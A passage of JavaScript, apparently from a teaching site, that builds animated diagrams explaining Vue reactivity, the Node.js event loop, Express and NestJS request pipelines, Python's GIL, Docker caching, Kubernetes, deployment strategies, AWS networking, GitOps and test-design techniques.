    {edges:base,off:['h','k'],cap:'<code>reactive({ name, count })</code> returns a <b>proxy</b>. Nobody has read it yet.'},
    {edges:[...base,['n','h']],cur:['h','n'],off:['k'],hot:[['n','h']],tag:{n:'track'},cap:'The Header renders and reads <b>name</b>. The proxy notes: Header depends on name.'},
    {cur:['k','c'],hot:[['c','k']],tag:{c:'track'},cap:'The Counter renders and reads <b>count</b>. Dependencies are kept for each property.'},
    {cur:['c'],hot:[['c','k']],tag:{c:'trigger',k:'queued'},cap:'<code>state.count++</code> <b>triggers</b> whoever read count. The Counter is put in a queue. Two more changes wouldn’t queue it again.'},
    {ok:['k'],off:['h'],tag:{k:'rendered once',h:'not touched'},cap:'In the next microtask the Counter renders once. The Header never read count, so Vue leaves it alone.'},
    {edges:base.concat([['n','h']]),bad:['k'],tag:{k:'holds a copy'},cap:'If the Counter had used <code>const { count } = state</code>, it would hold a plain number. There would be no link, and no update.'}]});
};

// Backend: the Node.js loop, Express middleware, and Python's GIL.
VIZ.ndloop=el=>{
  const b=hd(el,'Animated: one round of the event loop','Four phases in a fixed order. Two small queues are emptied after every callback.');
  const N={m:['script',0.1,0.1],q:['nextTick + promises',0.7,0.1],t:['timers',0.1,0.85],p:['poll',0.37,0.85],c:['check',0.64,0.85],x:['close',0.92,0.85]},E=[['m','t'],['t','p'],['p','c'],['c','x']];
  flowViz(b,{h:220,N,E,states:[
    {cur:['m'],tag:{m:'sync'},cap:'First the whole script runs. Timers, promises and <code>setImmediate</code> only <b>sign up</b> here.'},
    {cur:['q'],ok:['m'],tag:{q:'nextTick, promise'},edges:[['m','q'],...E],hot:[['m','q']],cap:'The script is done, so Node empties both queues: every <code>nextTick</code>, then every promise callback.'},
    {cur:['t'],hot:[['m','t']],tag:{t:'timeout'},cap:'The loop starts. The <b>timers</b> phase runs callbacks that are due. If the 1 ms hasn’t passed yet, the timer waits for the next round.'},
    {cur:['p'],hot:[['t','p']],tag:{p:'file, socket'},cap:'<b>Poll</b> runs the callbacks of finished I/O. With nothing else to do, Node waits here and uses no CPU.'},
    {cur:['q'],tag:{q:'after each callback'},edges:[...E,['p','q']],hot:[['p','q']],cap:'After <b>every single callback</b>, the two queues are emptied again before the loop goes on.'},
    {cur:['c'],hot:[['p','c']],tag:{c:'immediate'},cap:'<b>Check</b> comes right after poll. That’s why <code>setImmediate</code> beats <code>setTimeout(0)</code> when both start inside an I/O callback.'},
    {cur:['x'],hot:[['c','x']],edges:E,cap:'Close events run last. If there’s still a timer, a socket or a request open, another round starts. If not, the process ends.'},
    {bad:['p'],off:['c','x','t'],tag:{p:'busy for 300 ms'},cap:'One slow callback <b>stops everything</b>. No timer fires and no other request is answered until it returns.'}]});
};
VIZ.ndmw=el=>{
  const b=hd(el,'Animated: a request through the middleware','Each function answers, calls next(), or throws. Order is everything.');
  const N={j:['json',0.06,0.12],l:['log',0.35,0.12],a:['auth',0.62,0.12],r:['route',0.93,0.12],e:['error handler',0.3,0.88],s:['response',0.93,0.88]},E=[['j','l'],['l','a'],['a','r']];
  const ok=[...E,['r','s']];
  flowViz(b,{h:230,N,E,states:[
    {cur:['j'],off:['e','s'],tag:{j:'next()'},cap:'The request arrives. <code>express.json()</code> reads the body into <code>req.body</code> and calls <b>next()</b>.'},
    {ok:['j'],cur:['l'],off:['e','s'],hot:[['j','l']],tag:{l:'next()'},cap:'The logger notes the start time and passes the request on. It writes its line later, when the response finishes.'},
    {ok:['j','l'],cur:['a'],off:['e','s'],hot:[['l','a']],tag:{a:'next()'},cap:'The auth middleware checks the token and puts the user on <code>req.user</code>.'},
    {ok:['j','l','a'],cur:['r','s'],off:['e'],edges:ok,hot:[['a','r'],['r','s']],tag:{s:'200'},cap:'The route answers with <code>res.json()</code>. It doesn’t call next(), so nothing after it runs.'},
    {ok:['j','l'],bad:['a'],cur:['s'],off:['r','e'],edges:[...E,['a','s']],hot:[['a','s']],tag:{a:'no token',s:'401'},cap:'Without a token, auth answers itself. The route <b>never runs</b>. This only works because auth was registered first.'},
    {ok:['j','l','a','e'],bad:['r'],cur:['s'],edges:[...E,['r','e'],['e','s']],hot:[['r','e'],['e','s']],tag:{r:'throws 404',s:'404'},cap:'When a route throws, Express <b>skips</b> to the handler with four parameters. It turns the error into one clean response.'},
    {ok:['j'],bad:['l'],off:['a','r','e','s'],tag:{l:'forgot next()'},cap:'A middleware that neither answers nor calls <code>next()</code> leaves the request <b>hanging</b> until the client gives up.'}]});
};
VIZ.pygil=el=>{
  const b=hd(el,'Animated: who holds the GIL','Two pieces of work, A and B. Each needs 4 seconds. Where does the time go?');
  const run='var(--acc)',R=(a,z)=>[a,z,'run'],W_=(a,z)=>[a,z,'io'],Q=(a,z)=>[a,z,'wait'];
  const S=[
    {rows:[['A',[R(0,4)]],['B',[Q(0,4),R(4,8)]]],end:8,cap:'<b>One thread, calculations.</b> A runs, then B. Together they take 8 seconds.'},
    {rows:[['A',[R(0,1),Q(1,2),R(2,3),Q(3,4),R(4,5),Q(5,6),R(6,7)]],['B',[Q(0,1),R(1,2),Q(2,3),R(3,4),Q(4,5),R(5,6),Q(6,7),R(7,8)]]],end:8,cap:'<b>Two threads, calculations.</b> Only the thread with the GIL runs, so they take turns. Still 8 seconds, plus a little for switching.'},
    {rows:[['A',[R(0,.4),W_(.4,3.6),R(3.6,4)]],['B',[Q(0,.4),R(.4,.8),W_(.8,4),R(4,4.4)]]],end:4.4,cap:'<b>Two threads, waiting for the network.</b> A thread gives up the GIL while it waits. Both waits overlap: about 4 seconds.'},
    {rows:[['A',[R(0,4)]],['B',[R(0,4)]]],end:4,cap:'<b>Two processes, calculations.</b> Each has its own interpreter and its own GIL. 4 seconds on two cores.'},
    {rows:[['A',[R(0,4)]],['B',[R(0,4)]]],end:4,cap:'<b>The free-threaded build.</b> There’s no GIL, so two threads calculate at the same time. Your own locks matter more than ever.'}];
  const fill={run,io:'color-mix(in srgb, var(--ok) 30%, var(--panel))',wait:'transparent'},name={run:'runs Python',io:'waits for I/O',wait:'waits for the GIL'},short={run:'runs',io:'waits for I/O',wait:'waits for GIL'};
  stepPlayer(b,{h:210,states:S,render:(svg,s,d,W)=>{
    const x0=34,X=t=>x0+t/8.4*(W-x0-12),Y=i=>26+i*52;
    svg.selectAll('text.r').data(s.rows).join('text').attr('class','r').attr('x',8).attr('y',(r,i)=>Y(i)+24).attr('font-weight',700).attr('font-size',15).attr('fill','var(--ink)').text(r=>r[0]);
    const seg=s.rows.flatMap((r,i)=>r[1].map((g,j)=>({i,j,g})));
    svg.selectAll('rect.g').data(seg,q=>q.i+'-'+q.j).join(en=>en.append('rect').attr('class','g').attr('height',36).attr('rx',5).attr('x',q=>X(q.g[0])).attr('width',0)).attr('y',q=>Y(q.i)).transition().duration(d).attr('x',q=>X(q.g[0])+1).attr('width',q=>Math.max(2,X(q.g[1])-X(q.g[0])-2)).attr('fill',q=>fill[q.g[2]]).attr('stroke',q=>q.g[2]==='run'?run:q.g[2]==='io'?'var(--ok)':'var(--line2)').attr('stroke-dasharray',q=>q.g[2]==='wait'?'4 4':null);
    const y=136;
    svg.selectAll('line.ax').data([0]).join('line').attr('class','ax').attr('x1',x0).attr('x2',W-12).attr('y1',y).attr('y2',y).attr('stroke','var(--line2)');
    svg.selectAll('text.tk').data([0,2,4,6,8]).join('text').attr('class','tk').attr('x',X).attr('y',y+17).attr('text-anchor',t=>t?'middle':'start').attr('font-size',12).attr('fill','var(--mute)').text(t=>t+' s');
    svg.selectAll('line.end').data([s.end]).join('line').attr('class','end').attr('y1',18).attr('y2',y).attr('stroke','var(--ink)').attr('stroke-width',2).transition().duration(d).attr('x1',X).attr('x2',X);
    const ks=['run','io','wait'],lw=W<430?(W-12)/3:140,lg=svg.selectAll('g.lg').data(ks).join(en=>{const g=en.append('g').attr('class','lg');g.append('rect').attr('width',12).attr('height',12).attr('rx',3);g.append('text').attr('x',17).attr('y',10.5).attr('font-size',W<430?11:12.5).attr('fill','var(--mute)');return g;});
    lg.attr('transform',(k,i)=>`translate(${8+i*lw},${y+36})`);lg.select('rect').attr('fill',k=>fill[k]).attr('stroke',k=>k==='run'?run:k==='io'?'var(--ok)':'var(--line2)').attr('stroke-dasharray',k=>k==='wait'?'3 2':null);lg.select('text').text(k=>(W<430?short:name)[k]);
  }});
};
VIZ.nestflow=el=>{
  const b=hd(el,'Animated: one request through NestJS','Who may enter, is the input right, what is the answer? In that order.');
  const N={m:['middleware',0.1,0.1],g:['guard',0.5,0.1],i:['interceptor',0.88,0.1],p:['pipe',0.88,0.5],c:['controller',0.5,0.5],f:['filter',0.1,0.5],r:['response',0.67,0.92]},E=[['m','g'],['g','i'],['i','p'],['p','c']];
  flowViz(b,{h:250,N,E,states:[
    {cur:['m'],off:['f'],cap:'<b>Middleware</b> runs first: request id, cookies, body parsing. It doesn’t know which route will answer.'},
    {ok:['m'],cur:['g'],off:['f'],hot:[['m','g']],tag:{g:'allowed?'},cap:'The <b>guard</b> decides whether the request may go on. It can read the route’s metadata, such as the required role.'},
    {ok:['m','g'],cur:['i'],off:['f'],hot:[['g','i']],tag:{i:'start timer'},cap:'The <b>interceptor</b> wraps the rest. Its first half runs now.'},
    {ok:['m','g','i'],cur:['p'],off:['f'],hot:[['i','p']],tag:{p:'"42" to 42'},cap:'The <b>pipe</b> checks and converts the input. There’s no point in doing that for someone who isn’t allowed in.'},
    {ok:['m','g','i','p'],cur:['c'],off:['f'],hot:[['p','c']],cap:'The <b>controller</b> gets clean input and calls the service.'},
    {ok:['m','g','p','c'],cur:['i','r'],off:['f'],edges:[...E,['c','i'],['i','r']],hot:[['c','i'],['i','r']],tag:{i:'stop timer',r:'200'},cap:'On the way out, the <b>second half of the interceptor</b> runs. It can change the result.'},
    {ok:['m'],bad:['g'],cur:['f','r'],off:['i','p','c'],edges:[...E,['g','f'],['f','r']],hot:[['g','f'],['f','r']],tag:{g:'false',r:'403'},cap:'A guard says no. Interceptor, pipe and controller <b>never run</b>. The exception filter writes the 403.'},
    {ok:['m','g','i'],bad:['p'],cur:['f','r'],off:['c'],edges:[...E,['p','f'],['f','r']],hot:[['p','f'],['f','r']],tag:{p:'wrong input',r:'400'},cap:'The pipe throws. Again the <b>filter</b> answers, and the controller never sees the bad input.'}]});
};
VIZ.djreq=el=>{
  const b=hd(el,'Animated: a request through Django','In through the middleware, out through the middleware.');
  const N={s:['session',0.1,0.1],c:['CSRF',0.42,0.1],a:['auth',0.74,0.1],u:['URLs',0.92,0.5],v:['view',0.59,0.5],d:['model',0.32,0.5],t:['template',0.76,0.92],r:['response',0.1,0.92]},E=[['s','c'],['c','a'],['a','u'],['u','v']];
  flowViz(b,{h:250,N,E,states:[
    {cur:['s'],cap:'The first <b>middleware</b> loads the session from the cookie. The order is the order in <code>MIDDLEWARE</code>.'},
    {ok:['s'],cur:['c'],hot:[['s','c']],cap:'For a POST, the <b>CSRF</b> middleware compares the token of the form with the cookie.'},
    {ok:['s','c'],cur:['a'],hot:[['c','a']],tag:{a:'request.user'},cap:'<b>Authentication</b> sets <code>request.user</code>. It needs the session, so it comes after it.'},
    {ok:['s','c','a'],cur:['u'],hot:[['a','u']],tag:{u:'orders/5/'},cap:'The <b>URL patterns</b> are tried from top to bottom. The first match wins.'},
    {ok:['s','c','a','u'],cur:['v','d'],edges:[...E,['v','d']],hot:[['u','v'],['v','d']],tag:{d:'SQL'},cap:'The <b>view</b> asks the model. The query runs when the data is needed.'},
    {ok:['s','c','a','u','v','d'],cur:['t'],edges:[...E,['v','d'],['v','t']],hot:[['v','t']],cap:'A <b>template</b> or a serializer turns the data into HTML or JSON.'},
    {ok:['u','v','d','t'],cur:['a','c','s','r'],edges:[['a','c'],['c','s'],['s','r'],['t','a']],hot:[['a','c'],['c','s'],['s','r'],['t','a']],tag:{r:'200'},cap:'The response goes back through the middleware <b>in reverse</b>.'},
    {ok:['s'],bad:['c'],cur:['r'],off:['a','u','v','d','t'],edges:[...E,['c','r']],hot:[['c','r']],tag:{c:'wrong token',r:'403'},cap:'If a middleware answers itself, everything behind it is <b>skipped</b>. The view never runs.'}]});
};
VIZ.dkcache=el=>{
  const b=hd(el,'Animated: what is built again?','You change one line of code. Which steps come from the cache?');
  const A=['FROM node','COPY . .','npm ci','build'],B=['FROM node','COPY package','npm ci','COPY . .','build'];
  const S=[{l:A,st:'nnnn',cap:'<b>The slow order.</b> All files are copied first, then the packages are installed. The first build runs every step.'},
    {l:A,st:'cxww',cap:'Now you change one line in <code>app.js</code>. <b>COPY . .</b> has different input, so its layer is rebuilt.'},
    {l:A,st:'cxxx',cap:'Every step <b>below</b> a changed one runs again. <code>npm ci</code> takes a minute, although no package has changed.'},
    {l:B,st:'nnnnn',cap:'<b>The better order.</b> Copy only the package files, install, and copy the code afterwards.'},
    {l:B,st:'cccww',cap:'The same change again. The package files are the same, so <code>npm ci</code> comes <b>from the cache</b>.'},
    {l:B,st:'cccxx',cap:'Only the last two steps run. A minute becomes a few seconds, with <b>every</b> build.'}];
  const col={n:'var(--acc)',c:'var(--ok)',x:'var(--bad,#d6336c)',w:'var(--line2)'},lab={n:'runs',c:'cached',x:'runs again',w:'waiting'};
  stepPlayer(b,{h:236,states:S,render:(svg,s,d,W)=>{
    const w=Math.min(W-16,420),x=(W-w)/2,Y=i=>12+i*44,D=s.l.map((t,i)=>({t,i,k:s.st[i]}));
    svg.selectAll('rect.l').data(D,q=>q.i).join(en=>en.append('rect').attr('class','l').attr('rx',8).attr('height',36).attr('y',q=>Y(q.i))).attr('x',x).attr('width',w).transition().duration(d).attr('fill',q=>`color-mix(in srgb, ${col[q.k]} 14%, var(--panel))`).attr('stroke',q=>col[q.k]).attr('stroke-width',1.6);
    svg.selectAll('text.a').data(D,q=>q.i).join('text').attr('class','a').attr('x',x+14).attr('y',q=>Y(q.i)+23).attr('font-size',14).attr('font-weight',600).attr('font-family','JetBrains Mono, monospace').attr('fill','var(--ink)').text(q=>q.t);
    svg.selectAll('text.b').data(D,q=>q.i).join('text').attr('class','b').attr('x',x+w-14).attr('y',q=>Y(q.i)+23).attr('text-anchor','end').attr('font-size',13).attr('font-weight',600).attr('fill',q=>q.k==='w'?'var(--mute)':`color-mix(in srgb, ${col[q.k]} 78%, var(--ink))`).text(q=>lab[q.k]);
  }});
};
VIZ.k8apply=el=>{
  const b=hd(el,'Animated: what happens after kubectl apply','Nobody gives orders. Each part watches the API server and does its own job.');
  const N={u:['kubectl',0.1,0.1],a:['API server',0.5,0.1],e:['etcd',0.9,0.1],c:['controller',0.1,0.5],s:['scheduler',0.52,0.5],k:['kubelet',0.88,0.5],p:['pod',0.88,0.92],v:['Service',0.3,0.92]},E=[['u','a'],['a','e'],['a','c'],['a','s'],['a','k']];
  flowViz(b,{h:250,N,E,states:[
    {cur:['u','a'],off:['p'],hot:[['u','a']],tag:{u:'apply'},cap:'The <b>API server</b> receives the file. Who are you, may you do this, is the object valid?'},
    {ok:['u'],cur:['a','e'],off:['p'],hot:[['a','e']],tag:{e:'saved'},cap:'It stores the Deployment in <b>etcd</b>. From now on this is the desired state.'},
    {ok:['u','e'],cur:['c','a'],off:['p'],hot:[['a','c']],tag:{c:'3 pods'},cap:'The <b>controllers</b> notice it and create a ReplicaSet and three pod objects. Nothing is running yet.'},
    {ok:['u','e','c'],cur:['s','a'],off:['p'],hot:[['a','s']],tag:{s:'node 2'},cap:'The <b>scheduler</b> sees pods without a node, and writes down a suitable one for each.'},
    {ok:['u','e','c','s'],cur:['k','a'],off:['p'],hot:[['a','k']],tag:{k:'my pod'},cap:'The <b>kubelet</b> on that node notices its new pod.'},
    {ok:['u','a','e','c','s'],cur:['k','p'],edges:[...E,['k','p']],hot:[['k','p']],tag:{p:'starting'},cap:'It pulls the image and starts the container. Then it runs the probes.'},
    {ok:['u','a','e','c','s','k'],cur:['p','v'],edges:[...E,['k','p'],['v','p']],hot:[['v','p']],tag:{p:'ready'},cap:'The readiness probe succeeds. Only now does the <b>Service</b> send traffic to the pod.'},
    {ok:['u','a','e','s','k'],bad:['p'],cur:['c'],edges:[...E,['k','p']],hot:[['a','c']],tag:{p:'crashed',c:'2 of 3'},cap:'A pod is lost. The controller sees <b>2 instead of 3</b> and creates a new one. That’s how the cluster repairs itself.'}]});
};
VIZ.deploys=el=>{
  const b=hd(el,'Animated: rolling, blue-green and canary','Eight servers. Blue is the old version, green is the new one.');
  const S=[['Rolling','oooooooo',100,'All servers run version 1.'],['Rolling','nnoooooo',75,'Two servers are replaced. Once they’re ready, they get traffic. <b>Both versions</b> now answer.'],['Rolling','nnnnnnoo',25,'Step by step. If something is wrong, the way back takes as long as the way there.'],['Rolling','nnnnnnnn',0,'Finished, without extra servers and without downtime.'],
    ['Blue-green','oooonnnn',100,'Two complete environments. Version 2 is started and tested, but gets <b>no traffic</b> yet.'],['Blue-green','oooonnnn',0,'One switch: <b>everyone</b> is on version 2. Version 1 keeps running, so you’re back in seconds.'],
    ['Canary','ooooooon',95,'One server with the new version gets <b>5%</b> of the traffic. Compare errors and speed with the old one.'],['Canary','oooooonn',75,'The numbers are good, so the share grows. If they were bad, only a few users would have noticed.'],['Canary','nnnnnnnn',0,'At the end everyone is on the new version.']];
  const O='#3b7ddd',G='#2f9e62';
  stepPlayer(b,{h:200,states:S.map(([t,s,o,c])=>({t,s,o,cap:`<b>${t}.</b> ${c}`})),render:(svg,s,d,W)=>{
    const w=Math.min(W-16,480),x=(W-w)/2,c=w/8,q=Math.min(c-8,46);
    svg.selectAll('rect.s').data([...s.s]).join(en=>en.append('rect').attr('class','s').attr('rx',8).attr('y',22).attr('fill',O)).attr('x',(_,i)=>x+i*c+(c-q)/2).attr('width',q).attr('height',q).transition().duration(d).attr('fill',k=>k==='o'?O:G);
    svg.selectAll('text.v').data([...s.s]).join('text').attr('class','v').attr('x',(_,i)=>x+i*c+c/2).attr('y',22+q/2+5).attr('text-anchor','middle').attr('font-size',13).attr('font-weight',700).attr('fill','#fff').text(k=>k==='o'?'v1':'v2');
    svg.selectAll('text.h').data(['Users on each version']).join('text').attr('class','h').attr('x',x+4).attr('y',112).attr('font-size',13.5).attr('fill','var(--mute)').text(t=>t);
    svg.selectAll('rect.t').data([[0,s.o,O],[s.o,100-s.o,G]]).join(en=>en.append('rect').attr('class','t').attr('y',122).attr('height',30)).attr('fill',r=>r[2]).transition().duration(d).attr('x',r=>x+4+(w-8)*r[0]/100).attr('width',r=>(w-8)*r[1]/100);
    svg.selectAll('text.p').data([[s.o,O,'start',x+4,'v1'],[100-s.o,G,'end',x+w-4,'v2']]).join('text').attr('class','p').attr('x',r=>r[3]).attr('y',176).attr('text-anchor',r=>r[2]).attr('font-size',14).attr('font-weight',650).attr('fill','var(--ink)').text(r=>`${r[4]}: ${r[0]}%`);
  }});
};
VIZ.awsvpc=el=>{
  const b=hd(el,'Animated: the way through a VPC','In through the load balancer, out through NAT. The database does neither.');
  const N={i:['internet',0.1,0.1],g:['gateway',0.5,0.1],l:['ALB',0.5,0.5],a:['app',0.8,0.5],d:['database',0.8,0.92],n:['NAT',0.2,0.5],s:['S3',0.3,0.92]},E=[['i','g'],['g','l'],['l','a'],['a','d']];
  flowViz(b,{h:250,N,E,states:[
    {cur:['i','g'],off:['n','s'],hot:[['i','g']],cap:'A request arrives at the <b>internet gateway</b>, the door of the VPC.'},
    {ok:['i','g'],cur:['l'],off:['n','s'],hot:[['g','l']],tag:{l:'public, 443'},cap:'It goes to the <b>load balancer</b> in a public subnet. That’s the only part that accepts connections from everywhere.'},
    {ok:['i','g','l'],cur:['a'],off:['n','s'],hot:[['l','a']],tag:{a:'private, 3000'},cap:'The <b>app</b> is in a private subnet. Its security group only accepts the load balancer.'},
    {ok:['i','g','l','a'],cur:['d'],off:['n','s'],hot:[['a','d']],tag:{d:'5432'},cap:'The <b>database</b> only accepts the app. It has no route to the internet at all.'},
    {ok:['a','d','l'],cur:['n','g','i'],off:['s'],edges:[...E,['a','n'],['n','g']],hot:[['a','n'],['n','g'],['i','g']],tag:{a:'calls an API'},cap:'The app needs a payment API outside. It goes out through the <b>NAT gateway</b>. Nobody can come in that way.'},
    {ok:['a','d','l','g','i'],cur:['s'],off:['n'],edges:[...E,['a','s']],hot:[['a','s']],tag:{s:'endpoint'},cap:'For S3 there’s a free <b>gateway endpoint</b>. The traffic stays in the AWS network and doesn’t pay for NAT.'},
    {cur:['i'],bad:['d'],ok:['g','l','a'],off:['n','s'],tag:{i:'attacker',d:'no route'},cap:'Somebody tries to reach the database directly. There’s <b>no route and no rule</b> that allows it.'}]});
};
VIZ.argosync=el=>{
  const b=hd(el,'Animated: from a commit to the cluster','Git says how it should be. Argo CD keeps comparing.');
  const N={d:['developer',0.12,0.1],c:['CI',0.5,0.1],r:['registry',0.88,0.1],g:['Git config',0.15,0.5],a:['Argo CD',0.52,0.5],k:['cluster',0.88,0.5],h:['by hand',0.88,0.92]},E=[['d','c'],['c','r'],['c','g'],['g','a'],['a','k']];
  flowViz(b,{h:250,N,E,states:[
    {cur:['d','c'],off:['h'],hot:[['d','c']],tag:{c:'tests'},cap:'A developer merges code. <b>CI</b> tests it and builds the image.'},
    {ok:['d','c'],cur:['r'],off:['h'],hot:[['c','r']],tag:{r:'1.4.2'},cap:'The image goes to the <b>registry</b>. CI has no access to the cluster.'},
    {ok:['d','c','r'],cur:['g'],off:['h'],hot:[['c','g']],tag:{g:'tag: 1.4.2'},cap:'CI opens a pull request in the <b>config repository</b> with the new tag. Somebody approves it.'},
    {ok:['d','c','r','g'],cur:['a'],off:['h'],hot:[['g','a']],tag:{a:'OutOfSync'},cap:'<b>Argo CD</b> notices: Git says 1.4.2, the cluster runs 1.4.1.'},
    {ok:['d','c','r','g','a'],cur:['k'],off:['h'],hot:[['a','k']],tag:{a:'Synced',k:'1.4.2'},cap:'It applies the change. The cluster <b>pulls</b> its state. Nobody pushed into it.'},
    {ok:['g','r'],bad:['k'],cur:['h','a'],edges:[...E,['h','k']],hot:[['h','k']],tag:{k:'replicas: 9',a:'OutOfSync'},cap:'Someone changes the number of replicas by hand. Argo CD sees the <b>drift</b>.'},
    {ok:['g','r','k'],cur:['a'],off:['h'],hot:[['g','a'],['a','k']],tag:{a:'self-heal',k:'as in Git'},cap:'With <b>self-heal</b> it puts the state from Git back. To roll back a release, use <code>git revert</code>.'}]});
};
VIZ.awedge=el=>{
  const b=hd(el,'Animated: how a CDN answers','A user in Pune, a server in Mumbai or far away.');
  const N={u:['user',0.1,0.1],d:['Route 53',0.5,0.1],e:['CloudFront',0.5,0.5],w:['WAF',0.9,0.5],s:['S3',0.12,0.92],l:['ALB',0.88,0.92]},E=[['u','d'],['u','e'],['e','s'],['e','l']];
  flowViz(b,{h:250,N,E,states:[
    {cur:['u','d'],hot:[['u','d']],tag:{d:'nearest edge'},cap:'<b>DNS</b> answers with the address of an edge location near the user.'},
    {ok:['d'],cur:['u','e'],hot:[['u','e']],tag:{e:'TLS ends here'},cap:'The browser connects to <b>CloudFront</b>. The way is short, so the connection is quick.'},
    {ok:['d'],cur:['w','e'],edges:[...E,['e','w']],hot:[['e','w']],tag:{w:'ok'},cap:'The <b>WAF</b> checks the request before anything else happens.'},
    {ok:['d','w'],cur:['e','s'],hot:[['e','s']],tag:{e:'miss',s:'app.js'},cap:'<b>Miss:</b> the file isn’t here yet. CloudFront gets it from S3 and keeps a copy.'},
    {ok:['d','w'],cur:['e','u'],off:['s','l'],hot:[['u','e']],tag:{e:'hit: 8 ms'},cap:'<b>Hit:</b> the next user gets the copy. Nobody has to ask the origin.'},
    {ok:['d','w','s'],cur:['e','l'],hot:[['e','l']],tag:{l:'/cart'},cap:'A personal answer isn’t cached. It goes to the <b>load balancer</b>, over Amazon’s fast network.'},
    {ok:['d'],bad:['w'],cur:['u'],off:['e','s','l'],edges:[...E,['e','w']],tag:{u:'attacker',w:'403'},cap:'An attack is stopped <b>at the edge</b>. Your servers don’t notice it.'}]});
};
VIZ.boundary=el=>{
  const b=hd(el,'Animated: which ages do you test?','A field accepts ages from 18 to 60.');
  const O='#3b7ddd',G='#2f9e62',R='#d64545';
  const S=[[[],'A field accepts <b>18 to 60</b>. Testing every number would take all day. Which ones are worth it?'],
    [[5,35,80],'<b>Equivalence partitioning:</b> three groups, one value of each. Every other value in a group should behave the same.'],
    [[17,18],'<b>Lower edge:</b> 17 must be refused, 18 accepted. This finds <code>&gt; 18</code> written instead of <code>&gt;= 18</code>.'],
    [[60,61],'<b>Upper edge:</b> 60 must be accepted, 61 refused.'],
    [[5,17,18,35,60,61,80],'Both together: <b>seven tests</b> instead of hundreds. Then add empty, text, 18.5 and −1.']];
  stepPlayer(b,{h:170,states:S.map(([v,cap])=>({v,cap})),render:(svg,s,d,W)=>{
    const x0=14,w=W-28,X=a=>x0+w*a/85,ok=a=>a>=18&&a<=60;
    svg.selectAll('rect.z').data([[0,17.5,R,'refused'],[17.5,60.5,G,'accepted'],[60.5,85,R,'refused']]).join('rect').attr('class','z').attr('x',r=>X(r[0])).attr('width',r=>X(r[1])-X(r[0])).attr('y',74).attr('height',34).attr('fill',r=>r[2]).attr('opacity',.2);
    svg.selectAll('text.z').data([[8.75,'refused'],[39,'accepted'],[72.75,'refused']]).join('text').attr('class','z').attr('x',r=>X(r[0])).attr('y',95).attr('text-anchor','middle').attr('font-size',12).attr('fill','var(--ink)').text(r=>r[1]);
    svg.selectAll('text.e').data([[18,'18'],[60,'60']]).join('text').attr('class','e').attr('x',r=>X(r[0]-.5)).attr('y',128).attr('text-anchor','middle').attr('font-size',12.5).attr('font-weight',650).attr('fill','var(--mute)').text(r=>r[1]);
    const dx={17:-9,18:15,60:-13,61:13};
    const g=svg.selectAll('g.p').data(s.v,k=>k).join(en=>{const g=en.append('g').attr('class','p').attr('opacity',0);g.append('line').attr('y1',52).attr('y2',74).attr('stroke-width',2);g.append('circle').attr('cy',38).attr('r',13);g.append('text').attr('y',42.5).attr('text-anchor','middle').attr('font-size',12).attr('font-weight',700).attr('fill','#fff');return g;},u=>u,ex=>ex.remove());
    g.select('line').attr('x1',a=>X(a)+(dx[a]||0)).attr('x2',a=>X(a===18?17.6:a===60?60.4:a)).attr('stroke',a=>ok(a)?G:R);
    g.select('circle').attr('cx',a=>X(a)+(dx[a]||0)).attr('fill',a=>ok(a)?G:R);g.select('text').attr('x',a=>X(a)+(dx[a]||0)).text(a=>a);
    g.transition().duration(d).attr('opacity',1);
  }});
};
VIZ.slwait=el=>{
  const b=hd(el,'Animated: sleep against a real wait','The button appears after a different time in each run.');
  const G='#2f9e62',R='#d64545',Y='#c78a12';
  const S=[[2,'Run 1: the button is there after <b>2 seconds</b>. The sleep still waits 5. The explicit wait clicks at once.'],[4,'Run 2: a little slower, after <b>4 seconds</b>. Sleep wastes one second, the explicit wait none.'],[7,'Run 3: a busy server, <b>7 seconds</b>. The sleep is over too early and the <b>test fails</b>. The explicit wait (up to 10 s) passes.'],[11,'Run 4: after 10 seconds it’s still not there. Now both fail, and that’s right: <b>11 seconds</b> is a real problem.']];
  stepPlayer(b,{h:190,states:S.map(([t,cap])=>({t,cap})),render:(svg,s,d,W)=>{
    const x0=10,w=W-20,X=t=>x0+w*t/12,ok=s.t<=10;
    const rows=[['Thread.sleep(5000)',5,s.t<=5],['explicit wait, up to 10 s',Math.min(s.t,10),ok]];
    svg.selectAll('text.n').data(rows).join('text').attr('class','n').attr('x',x0).attr('y',(_,i)=>24+i*66).attr('font-size',13).attr('font-weight',650).attr('fill','var(--ink)').text(r=>r[0]);
    svg.selectAll('rect.bg').data(rows).join('rect').attr('class','bg').attr('x',x0).attr('width',w).attr('y',(_,i)=>32+i*66).attr('height',24).attr('rx',6).attr('fill','var(--line)').attr('opacity',.6);
    svg.selectAll('rect.b').data(rows).join(en=>en.append('rect').attr('class','b').attr('x',x0).attr('y',(_,i)=>32+i*66).attr('height',24).attr('rx',6).attr('width',0)).transition().duration(d).attr('width',r=>X(r[1])-x0).attr('fill',r=>r[2]?G:R);
    svg.selectAll('text.r').data(rows).join('text').attr('class','r').attr('x',x0+8).attr('y',(_,i)=>49+i*66).attr('font-size',12.5).attr('font-weight',700).attr('fill','#fff').text(r=>r[2]?`${r[1]} s`:'fails');
    svg.selectAll('line.a').data([[28,60],[94,154]]).join(en=>en.append('line').attr('class','a').attr('y1',r=>r[0]).attr('y2',r=>r[1]).attr('stroke',Y).attr('stroke-width',2.5).attr('stroke-dasharray','5 4')).transition().duration(d).attr('x1',X(s.t)).attr('x2',X(s.t));
    svg.selectAll('text.a').data([s.t]).join('text').attr('class','a').attr('y',170).attr('x',t=>Math.min(X(t),W-64)).attr('text-anchor','middle').attr('font-size',12.5).attr('font-weight',650).attr('fill','var(--ink)').text(t=>`button at ${t} s`);
  }});
};
VIZ.fwlayers=el=>{
  const b=hd(el,'Animated: one test goes through the layers','Each layer only knows the one below it.');
  const N={t:['test',0.5,0.1],p:['login page',0.22,0.5],a:['API client',0.78,0.5],c:['core: waits, driver',0.3,0.92],b:['app',0.85,0.92]},E=[['t','p'],['t','a'],['p','c'],['c','b'],['a','b']];
  flowViz(b,{h:250,N,E,states:[
    {cur:['t'],cap:'The <b>test</b> says what should happen: “a blocked user can’t sign in”. It knows no locators.'},
    {ok:['t'],cur:['a','b'],hot:[['t','a'],['a','b']],tag:{a:'user'},cap:'The data comes through the <b>API client</b>, because that’s fast: one blocked user, only for this test.'},
    {ok:['t','a'],cur:['p'],hot:[['t','p']],tag:{p:'signInAs(…)'},cap:'The test calls the <b>page object</b>. It knows where the fields are.'},
    {ok:['t','a','p'],cur:['c','b'],hot:[['p','c'],['c','b']],tag:{c:'click'},cap:'The <b>core</b> waits for the element and controls the browser.'},
